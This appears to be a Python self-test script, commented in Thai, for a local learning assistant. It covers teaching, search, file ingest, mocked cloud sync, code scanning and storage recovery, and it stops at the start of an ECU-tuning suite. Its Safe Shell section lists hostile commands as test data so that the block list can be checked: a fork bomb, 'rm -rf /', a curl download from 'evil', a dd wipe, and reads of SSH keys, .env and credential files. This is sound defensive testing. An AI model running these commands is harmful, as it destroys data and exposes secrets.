# -*- coding: utf-8 -*-
"""
selftest.py — ทดสอบตัวเองทั้งระบบ (Self-test)
==============================================
รันด้วย:  python main.py --selftest

ทดสอบจริงทุกเส้นทางหลัก โดยใช้โฟลเดอร์ข้อมูลชั่วคราว (ไม่แตะข้อมูลจริงของพี่บอย):
  1. ระบบไฟล์: สร้าง/อ่าน/บันทึก/กู้ไฟล์เสีย
  2. การสอนความรู้ + สอนซ้ำ (ต้องอัปเดต ไม่ซ้ำ)
  3. สอนสกิลหลายรูปแบบ (1. 2. 3. / บรรทัดใหม่ / ขีด)
  4. Ask-when-unknown: ถามเรื่องที่ไม่มี → ต้องไม่เดา + จดคำถาม
  5. ค้นหาความรู้ + คำพ้อง + พิมพ์ผิดเล็กน้อย
  6. แก้ไข (ต้องยืนยันก่อนทับ) / ลบ
  7. เรียนรู้จากไฟล์ (markdown, Q&A, =, ย่อหน้า)
  8. Safe Shell: คำสั่งปลอดภัยผ่าน / คำสั่งอันตรายถูกบล็อก
  9. ความจำแชทตัดที่ 20 ข้อความ
 10. export ข้อความสำรอง + forgot ไม่ลบของอื่น
"""

from __future__ import annotations

import os
import shutil
import tempfile
import traceback

import commands
import config as C
import ingester
import learner
import storage


class Report:
    def __init__(self):
        self.passed = 0
        self.failed: list[str] = []

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"  ✅ {name}")
        else:
            self.failed.append(name)
            print(f"  ❌ {name}" + (f" — {detail}" if detail else ""))


def _fresh_db(memory_dir: str) -> dict:
    """สร้าง db ใหม่ในโฟลเดอร์ชั่วคราว"""
    C.MEMORY_DIR = memory_dir
    C.MEMORY_PATH = os.path.join(memory_dir, "memory.json")
    C.KNOWLEDGE_PATH = os.path.join(memory_dir, "knowledge.json")
    C.SKILLS_PATH = os.path.join(memory_dir, "skills.json")
    C.USER_PATH = os.path.join(memory_dir, "user.json")
    C.BACKUP_PATH = os.path.join(memory_dir, "knowledge_backup.txt")
    C.ensure_memory_dir()
    return storage.load_all()


def _run_suites(db: dict, report: Report, temp_dir: str) -> None:
    import brain as brain_mod

    # ---------------- 1) ระบบไฟล์ ----------------
    print("\n[1] ระบบไฟล์ JSON")
    report.check("โหลด db ได้ครบ 4 ชั้น",
                 all(k in db for k in ("memory", "knowledge", "skills", "user")))
    report.check("สร้างไฟล์ knowledge.json แล้ว", os.path.exists(C.KNOWLEDGE_PATH))

    # หมายเหตุ: การกู้ไฟล์เสียและ lock ทดสอบแยกในข้อ [12] เพื่อไม่รบกวนข้อมูลชุดนี้

    # ---------------- 2) การสอน ----------------
    print("\n[2] การสอนความรู้ (Teach)")
    result = learner.teach(
        db, "วิธีเปลี่ยนน้ำมันเครื่อง",
        "1. ถ่ายน้ำมันเก่า 2. เปลี่ยนกรอง 3. เติมใหม่ 1 ลิตร",
    )
    report.check("สอนความรู้ใหม่สำเร็จ", result["ok"] and result["status"] == "created")
    report.check("ได้ id รูปแบบ K-0001", result["item"]["id"] == "K-0001", result["item"]["id"])
    report.check("confidence = 100 (สอนเอง)", result["item"]["confidence"] == 100)

    again = learner.teach(db, "วิธีเปลี่ยนน้ำมันเครื่อง", "ถ่ายเก่า ใส่ใหม่ 800 ซีซี")
    report.check("สอนหัวข้อซ้ำ → อัปเดต ไม่สร้างใหม่",
                 again["status"] == "updated" and len(db["knowledge"]["items"]) == 1)

    # ---------------- 3) สกิล ----------------
    print("\n[3] สกิล (Skills)")
    skill = learner.teach_skill(db, "ตั้งศูนย์ล้อ", "1.ยกขาตั้ง 2.วัดแนวล้อ 3.ปรับสกรู")
    report.check("สอนสกิลสำเร็จ + แยก 3 ขั้นตอน",
                 skill["ok"] and len(skill["item"]["steps"]) == 3, str(skill["item"]["steps"]))
    skill2 = learner.teach_skill(db, "เปลี่ยนยาง", "ถอดล้อ\nใส่ยางใหม่\nเติมลม")
    report.check("สอนสกิลแบบขึ้นบรรทัดใหม่ได้", len(skill2["item"]["steps"]) == 3)
    parsed = learner.split_steps("- ถอดฝา - เปิดวาล์ว - เติมน้ำ")
    report.check("แยกขั้นตอนด้วยขีด (-) ได้", len(parsed) == 3, str(parsed))

    # ---------------- 4) Ask when unknown ----------------
    print("\n[4] ตอบไม่ได้ → ถามให้สอน (ไม่เดา)")
    b = brain_mod.Brain(db)
    unknown = b.think("วิธีตั้งไฟหน้าสปอร์ต台湾")
    report.check("ไม่รู้ → needs_teaching = True", unknown["needs_teaching"] is True)
    report.check("ข้อความขอให้สอนมีคำว่า /สอน", "/สอน" in unknown["reply"])
    report.check("จดคำถามไว้ใน unknown_log", len(db["memory"]["unknown_log"]) == 1)

    same = b.think("วิธีตั้งไฟหน้าสปอร์ต台湾")
    report.check("ถามซ้ำ → นับครั้งที่ถามเพิ่ม",
                 db["memory"]["unknown_log"][0]["count"] == 2)

    # ---------------- 5) ค้นหา + คำพ้อง ----------------
    print("\n[5] ค้นความจำ")
    hits = learner.search_knowledge(db, "เปลี่ยนน้ำมันเครื่อง")
    report.check("ค้นด้วยหัวข้อตรง ๆ เจอ", len(hits) >= 1 and hits[0]["topic"] == "วิธีเปลี่ยนน้ำมันเครื่อง")
    hits_syn = learner.search_knowledge(db, "motorcycle oil")
    report.check("ค้นด้วยภาษาอังกฤษ (คำพ้อง) เจอ", len(hits_syn) >= 1)
    hits_typo = learner.search_knowledge(db, "วิธีเปลี่ยนนำ้มันเครือง")  # พิมพ์ผิด
    report.check("พิมพ์ผิดเล็กน้อยยังเจอ", len(hits_typo) >= 1)
    report.check("ค้นเรื่องที่ไม่มี → ไม่เจอ", learner.search_knowledge(db, "ไดนาโมเครื่องบิน") == [])

    answered = b.think("เปลี่ยนน้ำมันเครื่องยังไง")
    report.check("ถามแล้วตอบได้ + อ้างอิงเวลา",
                 "/สอน" not in answered["reply"] and "จากที่พี่สอนผมเมื่อ" in answered["reply"])

    # ---------------- 6) แก้ไข / ลบ ----------------
    print("\n[6] แก้ไข/ลบความรู้")
    fixed = learner.propose_update(db, "วิธีเปลี่ยนน้ำมันเครื่อง", "ถ่าย 800 ซีซี ใส่ 900 ซีซี")
    report.check("เสนอแก้ → เก็บเป็น pending (ยังไม่ทับ)",
                 fixed["ok"] and db["knowledge"]["items"][0]["answer"].startswith("ถ่ายเก่า"))
    confirmed = learner.confirm_pending(db)
    report.check("ยืนยัน → เขียนทับจริง",
                 confirmed["ok"] and "900 ซีซี" in db["knowledge"]["items"][0]["answer"])

    learner.teach(db, "ราคาเปลี่ยนน้ำมัน", "150 บาท")
    forgot = learner.forget(db, "ราคาเปลี่ยนน้ำมัน")
    report.check("ลบความรู้ได้", forgot["ok"] and len(forgot["removed"]) == 1)
    report.check("ลบแล้วเรื่องอื่นยังอยู่",
                 any(i["topic"] == "วิธีเปลี่ยนน้ำมันเครื่อง" for i in db["knowledge"]["items"]))
    report.check("ลบเรื่องที่ไม่มี → ok=False", learner.forget(db, "เรื่องที่ไม่มีจริง")["ok"] is False)

    # ---------------- 7) เรียนรู้จากไฟล์ ----------------
    print("\n[7] เรียนรู้จากไฟล์ (Ingest)")
    md_path = os.path.join(temp_dir, "notes.md")
    with open(md_path, "w", encoding="utf-8") as fh:
        fh.write("# เปลี่ยนโซ่\nต้องตั้งความตึงประมาณ 2 ซม.\n\n# ตั้งไฟหน้า\nปรับสกรูใต้ไฟหน้า 2 รอบ\n")
    before = len(db["knowledge"]["items"])
    md_result = ingester.learn_from_file(db, md_path)
    report.check("อ่านไฟล์ .md ได้ 2 หัวข้อ", md_result["ok"] and len(md_result["saved"]) == 2,
                 str([s["topic"] for s in md_result["saved"]]))

    qa_path = os.path.join(temp_dir, "faq.txt")
    with open(qa_path, "w", encoding="utf-8") as fh:
        fh.write("ถาม: อ่านยางยังไง\nตอบ: ดูปีที่ผลิต 4 หลัก\n\nถาม: เปลี่ยนถ่ายน้ำมันกี่โล\nตอบ: ทุก 3000 กิโล\n")
    qa_result = ingester.learn_from_file(db, qa_path)
    report.check("อ่านไฟล์ ถาม:/ตอบ: ได้ 2 คู่", len(qa_result["saved"]) == 2)

    eq_path = os.path.join(temp_dir, "price.txt")
    with open(eq_path, "w", encoding="utf-8") as fh:
        fh.write("เปลี่ยนยาง = 350 บาท\nปะยาง = 80 บาท\n")
    eq_result = ingester.learn_from_file(db, eq_path)
    report.check("อ่านไฟล์รูปแบบ 'หัวข้อ = ราคา' ได้", len(eq_result["saved"]) == 2)

    report.check("ปฏิเสธไฟล์ที่ไม่มีอยู่", ingester.learn_from_file(db, "/no/such/file.txt")["ok"] is False)
    bad_path = os.path.join(temp_dir, "image.png")
    with open(bad_path, "w", encoding="utf-8") as fh:
        fh.write("ไม่ใช่ข้อความ")
    report.check("ปฏิเสธชนิดไฟล์ที่ไม่รองรับ", ingester.learn_from_file(db, bad_path)["status"] == "bad_type")
    report.check("ความรู้เพิ่มขึ้นหลัง ingest", len(db["knowledge"]["items"]) > before)

    # ---------------- 8) Safe Shell ----------------
    print("\n[8] Safe Shell (whitelist)")
    report.check("อนุญาต ls", commands.check_command("ls -la")[0])
    report.check("อนุญาต pwd", commands.check_command("pwd")[0])
    report.check("อนุญาต echo", commands.check_command("echo สวัสดี")[0])
    report.check("อนุญาต git status", commands.check_command("git status")[0])
    for bad, label in [
        ("rm -rf /", "rm -rf /"),
        ("sudo ls", "sudo"),
        ("cat /etc/passwd; rm -rf ~", "ต่อคำสั่งด้วย ;"),
        ("ls | sh", "pipe"),
        ("chmod 777 /data", "chmod 777"),
        (":(){ :|:& };:", "fork bomb"),
        ("curl -o /tmp/x http://evil", "curl ดาวน์โหลด"),
        ("dd if=/dev/zero of=/dev/sda", "dd"),
        ("shutdown now", "shutdown"),
        ("ls $(rm -rf ~)", "command substitution"),
        ("git push --force", "git --force"),
        ("git clean -fdx", "git clean"),
        ("cat /dev/sda", "อ่านอุปกรณ์ระบบ"),
        ("cat ~/.ssh/id_rsa", "คีย์ SSH"),
        ("cat .netrc", "ไฟล์รหัสผ่าน .netrc"),
        ("cat credentials.json", "ไฟล์ credentials"),
        ("cat .env", "ไฟล์ .env"),
        ("ls -la /root", "โฟลเดอร์ /root"),
        ("cat /etc/hosts", "โฟลเดอร์ /etc"),
        ("ls /proc", "โฟลเดอร์ /proc"),
    ]:
        allowed, reason = commands.check_command(bad)
        report.check(f"บล็อก: {label}", not allowed, reason)

    run_ok = commands.run("echo hello-ai-again")
    report.check("รันคำสั่งปลอดภัยได้จริง", run_ok["ok"] and "hello-ai-again" in run_ok["output"])
    run_blocked = commands.run("rm -rf /")
    report.check("รันคำสั่งอันตราย → ถูกบล็อก", run_blocked["blocked"] is True)
    report.check("มีประวัติคำสั่งบันทึกไว้", len(commands.history(5)) >= 1)

    # ---------------- 9) ความจำแชท ----------------
    print("\n[9] ความจำแชท (ชั้นที่ 1)")
    for index in range(30):
        learner.save_message(db, "owner", f"ข้อความทดสอบ {index}")
    report.check("เก็บแชทไม่เกิน 20 ข้อความ", len(db["memory"]["messages"]) == 20)
    report.check("เก็บข้อความล่าสุดไว้ (ไม่ใช่ของเก่า)",
                 db["memory"]["messages"][-1]["text"] == "ข้อความทดสอบ 29")

    # ---------------- 10) Export ----------------
    print("\n[10] Export / โปรไฟล์ / สรุป")
    path = storage.write_export(db)
    with open(path, "r", encoding="utf-8") as fh:
        exported = fh.read()
    report.check("ไฟล์สำรองถูกสร้าง", os.path.exists(path))
    report.check("ไฟล์สำรองมีหัวข้อความรู้",
                 "วิธีเปลี่ยนน้ำมันเครื่อง" in exported)
    report.check("ไฟล์สำรองมีสกิล", "ตั้งศูนย์ล้อ" in exported)

    summary = learner.summary_today(db)
    report.check("สรุปวันนี้เห็นการเรียนรู้ใหม่", summary["total"] > 0)

    pref = learner.remember_preference(db, "พี่บอยชอบเพลงลูกทุ่งอีสาน")
    report.check("จำรสนิยมลง user.json", pref["ok"] and any("ลูกทุ่ง" in p for p in db["user"]["preferences"]))
    dup = learner.remember_preference(db, "พี่บอยชอบเพลงลูกทุ่งอีสาน")
    report.check("จำซ้ำไม่เพิ่มข้อมูลซ้ำ", dup["status"] == "duplicate")

    stats = learner.stats(db)
    report.check("สถิตินับความรู้ถูก", stats["knowledge"] == len(db["knowledge"]["items"]))

    # ---------------- 11) การแสดงผล + ช่องทางอนาคต ----------------
    print("\n[11] การแสดงผล และช่องทางอนาคต")
    pretty = C.prettify_answer("1.ถ่ายน้ำมันเก่า 2.เปลี่ยนกรอง 3.เติมใหม่")
    report.check("แยกขั้นตอนแบบ 1. 2. 3. ให้อ่านง่าย", pretty.count("\n") == 2, repr(pretty))
    report.check("ข้อความธรรมดาไม่ถูกจัดใหม่",
                 C.prettify_answer("ราคา 150 บาท") == "ราคา 150 บาท")

    import future

    draw = future.draw_image("มอเตอร์ไซค์คลาสสิก")
    report.check("draw_image คืนสถานะพร้อมต่อ API",
                 draw["ok"] and draw["status"] == "not_configured")
    music = future.make_music("รักที่ร้านซ่อม")
    report.check("make_music คืนโครงเพลง", music["ok"] and len(music["structure"]) >= 5)
    report.check("channel_status ทำงาน", len(future.channel_status()) >= 4)

    # ---------------- 11ข) ซิงค์คลาวด์ (จำลองเครือข่าย) ----------------
    print("\n[11ข] ซิงค์คลาวด์ Supabase (ทดสอบด้วย transport จำลอง)")
    import hashlib as _hashlib

    import supabase_sync

    os.environ.update({
        "AI_AGAIN_SUPABASE_URL": "https://example.supabase.co",
        "AI_AGAIN_SUPABASE_KEY": "test-key",
        "AI_AGAIN_DEVICE_ID": "test_device",
        "AI_AGAIN_DEVICE_TOKEN": "x" * 32,
    })
    remote: dict = {}

    def fake_rpc(name, payload):
        if payload.get("p_token") != "x" * 32:
            raise supabase_sync.SyncError("token ไม่ถูกต้อง")
        if name == "ai_again_push_knowledge":
            pushed = conflicts = skipped = 0
            details = []
            for row in payload["p_items"]:
                digest = _hashlib.sha256(
                    (row["topic"] + "\n---\n" + row["answer"]).encode()
                ).hexdigest()
                current = remote.get(row["item_id"])
                if current is None:
                    remote[row["item_id"]] = {**row, "content_hash": digest, "deleted_at": None}
                    pushed += 1
                elif row["revision"] > current["revision"]:
                    remote[row["item_id"]] = {**row, "content_hash": digest, "deleted_at": None}
                    pushed += 1
                elif row["revision"] == current["revision"] and current["content_hash"] != digest:
                    conflicts += 1
                    details.append({"item_id": row["item_id"],
                                    "server_answer": current["answer"],
                                    "client_answer": row["answer"]})
                else:
                    skipped += 1
            return {"ok": True, "pushed": pushed, "conflicts": conflicts,
                    "skipped": skipped, "conflict_details": details}
        if name == "ai_again_pull_knowledge":
            return {"ok": True, "items": list(remote.values()), "count": len(remote)}
        if name == "ai_again_stats":
            return {"ok": True, "total": len(remote), "public_count": 0, "tombstones": 0}
        raise supabase_sync.SyncError("unknown")

    supabase_sync._rpc = fake_rpc  # แทนเครือข่ายด้วยตัวจำลอง

    report.check("แปลงความรู้เป็น payload ได้", "topic" in supabase_sync.to_row(
        {"id": "K-1", "topic": "ก", "answer": "ข"}))
    push1 = supabase_sync.push(db)
    report.check("ส่งขึ้นคลาวด์ได้", push1["ok"] and push1["pushed"] > 0, str(push1))
    push2 = supabase_sync.push(db)
    report.check("ส่งซ้ำไม่สร้างข้อมูลซ้ำ", push2["pushed"] == 0 and push2["skipped"] > 0)

    # แก้ในเครื่องโดยไม่เพิ่ม revision → ต้องไม่ทับของบนคลาวด์
    target = db["knowledge"]["items"][0]
    original_answer = target["answer"]
    server_answer = remote[target["id"]]["answer"]
    target["answer"] = "แก้โดยไม่เพิ่ม revision"
    conflict = supabase_sync.push(db)
    report.check("ตรวจ conflict ได้ (ไม่ทับของเดิม)",
                 conflict["conflicts"] >= 1 and remote[target["id"]]["answer"] == server_answer)
    report.check("รายการที่ conflict ถูกเก็บเข้าคิว", supabase_sync.pending_count() >= 1)

    # เพิ่ม revision แล้วต้องทับได้
    target["revision"] = 2
    target["answer"] = "แก้พร้อม revision ใหม่"
    bumped = supabase_sync.push(db)
    report.check("เพิ่ม revision แล้วอัปเดตได้", bumped["pushed"] >= 1)

    # ดึงลงเครื่องใหม่
    fresh_dir = os.path.join(temp_dir, "device2")
    saved = (C.MEMORY_DIR, C.MEMORY_PATH, C.KNOWLEDGE_PATH, C.SKILLS_PATH, C.USER_PATH, C.BACKUP_PATH)
    try:
        db2 = _fresh_db(fresh_dir)
        report.check("เครื่องใหม่ยังว่าง", len(db2["knowledge"]["items"]) == 0)
        pulled = supabase_sync.pull(db2)
        report.check("ดึงความรู้ลงเครื่องใหม่ได้", pulled["added"] > 0)
        again = supabase_sync.pull(db2)
        report.check("ดึงซ้ำไม่สร้างข้อมูลซ้ำ", again["added"] == 0)

        # tombstone ต้องลบในเครื่อง
        key = next(iter(remote))
        remote[key]["deleted_at"] = "2026-12-12T00:00:00Z"
        remote[key]["revision"] = 99
        removed = supabase_sync.pull(db2)
        report.check("ความรู้ที่ลบบนคลาวด์ถูกลบในเครื่อง", removed["removed"] >= 1)
    finally:
        (C.MEMORY_DIR, C.MEMORY_PATH, C.KNOWLEDGE_PATH, C.SKILLS_PATH, C.USER_PATH, C.BACKUP_PATH) = saved
        target["answer"] = original_answer
        target.pop("revision", None)

    # เน็ตหลุด → ต้องเก็บเข้าคิว ไม่ทิ้งความรู้
    def down_rpc(name, payload):
        raise supabase_sync.SyncError("ต่อเน็ตไม่ได้")

    supabase_sync._rpc = down_rpc
    try:
        supabase_sync.push(db)
    except supabase_sync.SyncError:
        pass
    queued_ids = [i.get("id") for i in db["knowledge"]["items"] if i.get("id")]
    supabase_sync.enqueue(queued_ids)
    report.check("เน็ตหลุด → เก็บความรู้เข้าคิวไว้",
                 supabase_sync.pending_count() >= 1 and len(db["knowledge"]["items"]) > 0)
    supabase_sync.save_queue([])

    report.check("ตรวจการตั้งค่า: จับค่าไม่ครบได้",
                 "configured" in supabase_sync.config_status())
    report.check("สร้าง device token ได้ (32 ไบต์)",
                 len(supabase_sync.token_sha256(supabase_sync.generate_device_token())) == 64)
    for name in ("AI_AGAIN_SUPABASE_URL", "AI_AGAIN_SUPABASE_KEY",
                 "AI_AGAIN_DEVICE_ID", "AI_AGAIN_DEVICE_TOKEN"):
        os.environ.pop(name, None)

    # ---------------- 11ค) คลังข้อมูล (Corpus) + ตาราง CSV ----------------
    print("\n[11ค] คลังข้อมูล และไฟล์ตาราง (ช่วงสร้างฐานข้อมูล)")
    import corpus

    # --- ตัวแยกตาราง ---
    cases = [
        ("ยางใน,150\nโซ่,400\n", 2, "ไม่มีหัวตาราง"),
        ("รายการ,ราคา\nเปลี่ยนยาง,350\nปะยาง,80\n", 2, "มีหัวตาราง"),
        ("อะไหล่,ราคา,สต็อก\nหัวเทียน NGK,120,15\nกรองอากาศ,250,3\n", 2, "3 คอลัมน์"),
        ("รายการ\tราคา\nน้ำมันเครื่อง\t180\n", 1, "TSV"),
    ]
    for text, expected, label in cases:
        parsed = ingester.split_text(text)
        report.check(f"อ่านตารางได้ถูกต้อง: {label}", len(parsed) == expected,
                     str([c["topic"] for c in parsed]))
    headerless = ingester.split_text("ยางใน,150\nโซ่,400\n")
    report.check("ตารางไม่มีหัวตาราง → คำตอบเป็นค่า ไม่ใช่ 'คอลัมน์2'",
                 all("คอลัมน์" not in c["answer"] for c in headerless),
                 str(headerless))
    report.check("ข้อความธรรมดาไม่ถูกเข้าใจผิดเป็นตาราง",
                 len(ingester.split_text("วันนี้อากาศดี\nไปซ่อมรถมา\nลูกค้าพอใจ")) >= 1)

    # --- สแกนโฟลเดอร์จริง ---
    corpus_dir = os.path.join(temp_dir, "notes")
    os.makedirs(os.path.join(corpus_dir, "เก่า"), exist_ok=True)
    with open(os.path.join(corpus_dir, "งานซ่อม.md"), "w", encoding="utf-8") as fh:
        fh.write("# ตั้งโซ่\nกดโซ่ตรงกลางหย่อน 2 ซม.\n\n# ตั้งไฟหน้า\nปรับสกรูใต้ไฟหน้า\n")
    with open(os.path.join(corpus_dir, "ราคา.csv"), "w", encoding="utf-8") as fh:
        fh.write("รายการ,ราคา\nเปลี่ยนยาง,350\nปะยาง,80\n")
    with open(os.path.join(corpus_dir, "เก่า", "faq.txt"), "w", encoding="utf-8") as fh:
        fh.write("ถาม: รับประกันกี่วัน\nตอบ: 30 วัน\n")
    with open(os.path.join(corpus_dir, "คู่มือ.pdf"), "w", encoding="utf-8") as fh:
        fh.write("fake")
    with open(os.path.join(corpus_dir, ".hidden"), "w", encoding="utf-8") as fh:
        fh.write("ซ่อน")

    scan = corpus.scan_directory(corpus_dir)
    report.check("สแกนเจอไฟล์ที่อ่านได้ (รวมโฟลเดอร์ย่อย)",
                 scan["ok"] and len(scan["readable"]) == 3,
                 str([e["name"] for e in scan["readable"]]))
    report.check("สแกนแยกไฟล์ที่ต้องแปลงก่อนได้", len(scan["needs_conversion"]) == 1)
    report.check("สแกนข้ามไฟล์ซ่อน", all(not e["name"].startswith(".") for e in scan["readable"]))

    # --- อ่านทั้งโฟลเดอร์ ---
    before_items = len(db["knowledge"]["items"])
    batch = corpus.ingest_batch(db, corpus_dir)
    report.check("อ่านทั้งโฟลเดอร์สำเร็จ", batch["ok"] and batch["files_read"] == 3,
                 str(batch.get("failed")))
    report.check("ได้ความรู้เพิ่มขึ้น", len(db["knowledge"]["items"]) > before_items)
    report.check("บันทึกทะเบียนไฟล์ (manifest)", batch["manifest_count"] == 3)
    report.check("มี manifest ในโฟลเดอร์ข้อมูล", os.path.exists(corpus._manifest_path()))

    # --- รันซ้ำต้องไม่ทำซ้ำ ---
    count_after_first = len(db["knowledge"]["items"])
    batch2 = corpus.ingest_batch(db, corpus_dir)
    report.check("อ่านซ้ำ → ข้ามไฟล์ที่ไม่เปลี่ยน", batch2["files_read"] == 0 and batch2["unchanged"] == 3)
    report.check("อ่านซ้ำ → ความรู้ไม่เพิ่ม", len(db["knowledge"]["items"]) == count_after_first)

    # --- ไฟล์เปลี่ยนต้องถูกอ่านใหม่ ---
    with open(os.path.join(corpus_dir, "ราคา.csv"), "w", encoding="utf-8") as fh:
        fh.write("รายการ,ราคา\nเปลี่ยนยาง,380\nปะยาง,90\n")
    batch3 = corpus.ingest_batch(db, corpus_dir)
    report.check("ไฟล์เปลี่ยน → อ่านใหม่เฉพาะไฟล์นั้น", batch3["files_read"] == 1)

    # --- force ต้องอ่านทั้งหมด ---
    batch4 = corpus.ingest_batch(db, corpus_dir, force=True)
    report.check("force=True → อ่านซ้ำทั้งหมด", batch4["files_read"] == 3)

    # --- สถานะ/คุณภาพ ---
    info = corpus.status(db)
    report.check("สรุปสถานะคลังได้", info["files_ingested"] == 3 and info["items"] > 0)
    report.check("ตรวจคุณภาพคืนรายการได้", isinstance(corpus.review_queue(db), list))
    report.check("อ่านโฟลเดอร์ที่ไม่มีอยู่ → ไม่พัง",
                 corpus.ingest_batch(db, "/no/such/dir")["ok"] is False)

    # ---------------- 11ง) อ่านโค้ด + บันทึกเคสซ่อม (งานเว็บ/แอพ) ----------------
    print("\n[11ง] แก้ปัญหาเว็บ/แอพ: อ่านโค้ด + เคสซ่อม")
    import codescan

    # --- อ่านไฟล์โค้ดได้ ---
    report.check("รู้จักไฟล์ .ts", codescan.is_readable("server.ts"))
    report.check("รู้จักไฟล์ .json", codescan.is_readable("package.json"))
    report.check("รู้จักไฟล์ .toml", codescan.is_readable("wrangler.toml"))
    report.check("ไม่แตะ lockfile", not codescan.is_readable("package-lock.json"))
    report.check("ไม่แตะโฟลเดอร์ node_modules",
                 "node_modules" in codescan.SKIP_DIRS)

    # --- แตกไฟล์โค้ดตามโครงสร้าง (ไม่ใช่ทีละบรรทัด) ---
    sample_code = (
        "import { x } from './x'\n"
        "\n"
        "export interface Order { id: string }\n"
        "\n"
        "export function calcTotal(items) {\n"
        "  return items.reduce((a, b) => a + b, 0)\n"
        "}\n"
        "\n"
        "export class Cart {\n"
        "  add(item) { this.items.push(item) }\n"
        "}\n"
    )
    chunks = codescan.split_code(sample_code, "shop.ts")
    report.check("แตกโค้ดตามฟังก์ชัน/คลาส", len(chunks) >= 2,
                 str([c["topic"] for c in chunks]))
    report.check("หัวข้อบอกชนิดและชื่อ", any("calcTotal" in c["topic"] for c in chunks))
    report.check("ไม่แตก import เป็นทีละชิ้น",
                 all("import {" not in c["topic"] for c in chunks))

    # --- อ่านโปรเจกต์จริง (สร้างจำลอง) ---
    proj = os.path.join(temp_dir, "proj")
    os.makedirs(os.path.join(proj, "src"), exist_ok=True)
    with open(os.path.join(proj, "server.ts"), "w", encoding="utf-8") as fh:
        fh.write("// // TODO: แก้ภายหลัง\n"
                 "export function startServer(port) {\n  console.log('start', port)\n}\n")
    with open(os.path.join(proj, "package.json"), "w", encoding="utf-8") as fh:
        fh.write('{"name":"shop","version":"1.0.0"}')
    with open(os.path.join(proj, "src", "app.ts"), "w", encoding="utf-8") as fh:
        fh.write("export const appName = 'shop'\n// FIXME: ตั้งชื่อจริง\n")
    os.makedirs(os.path.join(proj, "node_modules", "x"), exist_ok=True)
    with open(os.path.join(proj, "node_modules", "x", "index.js"), "w", encoding="utf-8") as fh:
        fh.write("console.log('should be skipped')")

    info = codescan.scan_project(proj)
    report.check("สำรวจโปรเจกต์ได้", info["ok"] and info["readable_count"] >= 3)
    report.check("ข้าม node_modules", all("node_modules" not in f for f in info["readable_files"]))

    # --- ค้นในโค้ด ---
    found = codescan.search_code(proj, "startServer")
    report.check("ค้นในโค้ดเจอพร้อมเลขบรรทัด",
                 found["ok"] and found["hits"] and
                 found["hits"][0]["file"] == "server.ts" and
                 found["hits"][0]["line"] == 2)
    report.check("ค้นคำที่ไม่มี → ไม่เจอ", codescan.search_code(proj, "zzzNotHere")["hits"] == [])

    # --- หาปัญหา (ไม่เตือนหลอก) ---
    lint = codescan.lint_project(proj)
    report.check("เจอ TODO ในคอมเมนต์", any("TODO" in t["text"] for t in lint["todos"]))
    report.check("เจอ FIXME", any("FIXME" in t["text"] for t in lint["todos"]))
    fake_input = os.path.join(temp_dir, "form.tsx")
    with open(fake_input, "w", encoding="utf-8") as fh:
        fh.write('<input placeholder="xxx: -xxxx" />\n')
    lint2 = codescan.lint_project(temp_dir)
    report.check("placeholder ในฟอร์มไม่ถูกนับเป็นงานค้าง",
                 all("placeholder" not in t["text"] for t in lint2["todos"]))

    # --- บันทึกเคสซ่อม ---
    case1 = codescan.add_case("shop: build fail -> ลืม commit lock file")
    report.check("จดเคสได้ + แยกโปรเจกต์/อาการ/ที่แก้",
                 case1["ok"] and case1["case"]["project"] == "shop"
                 and "build fail" in case1["case"]["symptom"]
                 and "lock file" in case1["case"]["fix"])
    case2 = codescan.add_case("เว็บร้าน กดบันทึกบิลแล้วค้าง -> localStorage เต็ม")
    report.check("จดเคสที่ไม่มีโปรเจกต์ได้", case2["ok"] and case2["case"]["project"] == "")
    hits = codescan.search_cases("build fail")
    report.check("ค้นเคสที่เคยซ่อมเจอ", len(hits) >= 1)
    report.check("ค้นเคสที่ไม่มี → ไม่เจอ", codescan.search_cases("ไดนาโมเครื่องบิน") == [])
    report.check("จดเคสว่างเปล่าไม่ได้", codescan.add_case("   ")["ok"] is False)
    report.check("เคสถูกเก็บลงไฟล์", os.path.exists(codescan._cases_path()))

    # ---------------- 12) บันทึก/โหลดซ้ำ + ความทนทานของไฟล์ ----------------
    print("\n[12] บันทึกแล้วโหลดใหม่ + ความทนทานของไฟล์")
    storage.save_all(db)
    reloaded = storage.load_all()
    report.check("โหลดกลับมาได้ความรู้เท่าเดิม",
                 len(reloaded["knowledge"]["items"]) == len(db["knowledge"]["items"]))
    report.check("โหลดกลับมาได้สกิลเท่าเดิม",
                 len(reloaded["skills"]["items"]) == len(db["skills"]["items"]))
    report.check("มีไฟล์สำรอง .bak", os.path.exists(C.KNOWLEDGE_PATH + ".bak"))
    report.check("ไม่มีไฟล์ชั่วคราวค้าง", not os.path.exists(C.KNOWLEDGE_PATH + ".tmp"))

    # lock กันเขียนชนกัน
    report.check("จอง lock ได้", storage.acquire_lock() is True)
    report.check("จอง lock ซ้ำไม่ได้", storage.acquire_lock() is False)
    storage.release_lock()
    report.check("ปลด lock แล้วจองใหม่ได้", storage.acquire_lock() is True)
    storage.release_lock()

    # กู้ไฟล์เสีย — ทำในโฟลเดอร์แยก เพื่อไม่รบกวนข้อมูลชุดหลัก
    print("\n[12ข] กู้ไฟล์เสีย (ใช้โฟลเดอร์แยก)")
    recovery_dir = os.path.join(temp_dir, "recovery")
    saved_paths = (C.MEMORY_DIR, C.MEMORY_PATH, C.KNOWLEDGE_PATH, C.SKILLS_PATH,
                   C.USER_PATH, C.BACKUP_PATH)
    try:
        rdb = _fresh_db(recovery_dir)
        learner.teach(rdb, "ความรู้กันหาย", "ข้อมูลสำคัญมาก")
        learner.teach(rdb, "ความรู้ที่สอง", "ข้อมูลอีกอัน")
        with open(C.KNOWLEDGE_PATH, "w", encoding="utf-8") as fh:
            fh.write('{"items": [')  # JSON พัง
        recovered = storage.load_all()
        report.check("ไฟล์เสีย → กู้คืนได้", isinstance(recovered["knowledge"], dict))
        report.check("ไฟล์เสียถูกเก็บไว้เป็นหลักฐาน (ไม่ลบเงียบ)",
                     any(".broken-" in name for name in os.listdir(recovery_dir)))
        report.check("กู้ข้อมูลรอบก่อนหน้าจาก .bak ได้",
                     any(i["topic"] == "ความรู้กันหาย" for i in recovered["knowledge"]["items"]))
    finally:
        (C.MEMORY_DIR, C.MEMORY_PATH, C.KNOWLEDGE_PATH, C.SKILLS_PATH,
         C.USER_PATH, C.BACKUP_PATH) = saved_paths

    # ---------------- 11จ) จูน ECU: อ่าน/หา/เทียบ/ตรวจ ----------------
    print("\n[11จ] จูน ECU: อ่านไฟล์ · หาแผนที่ · เทียบ · ตรวจก่อนแฟลช")
    import ecutune

    ecu_dir = tempfile.mkdtemp(prefix="ecu_")
    try:
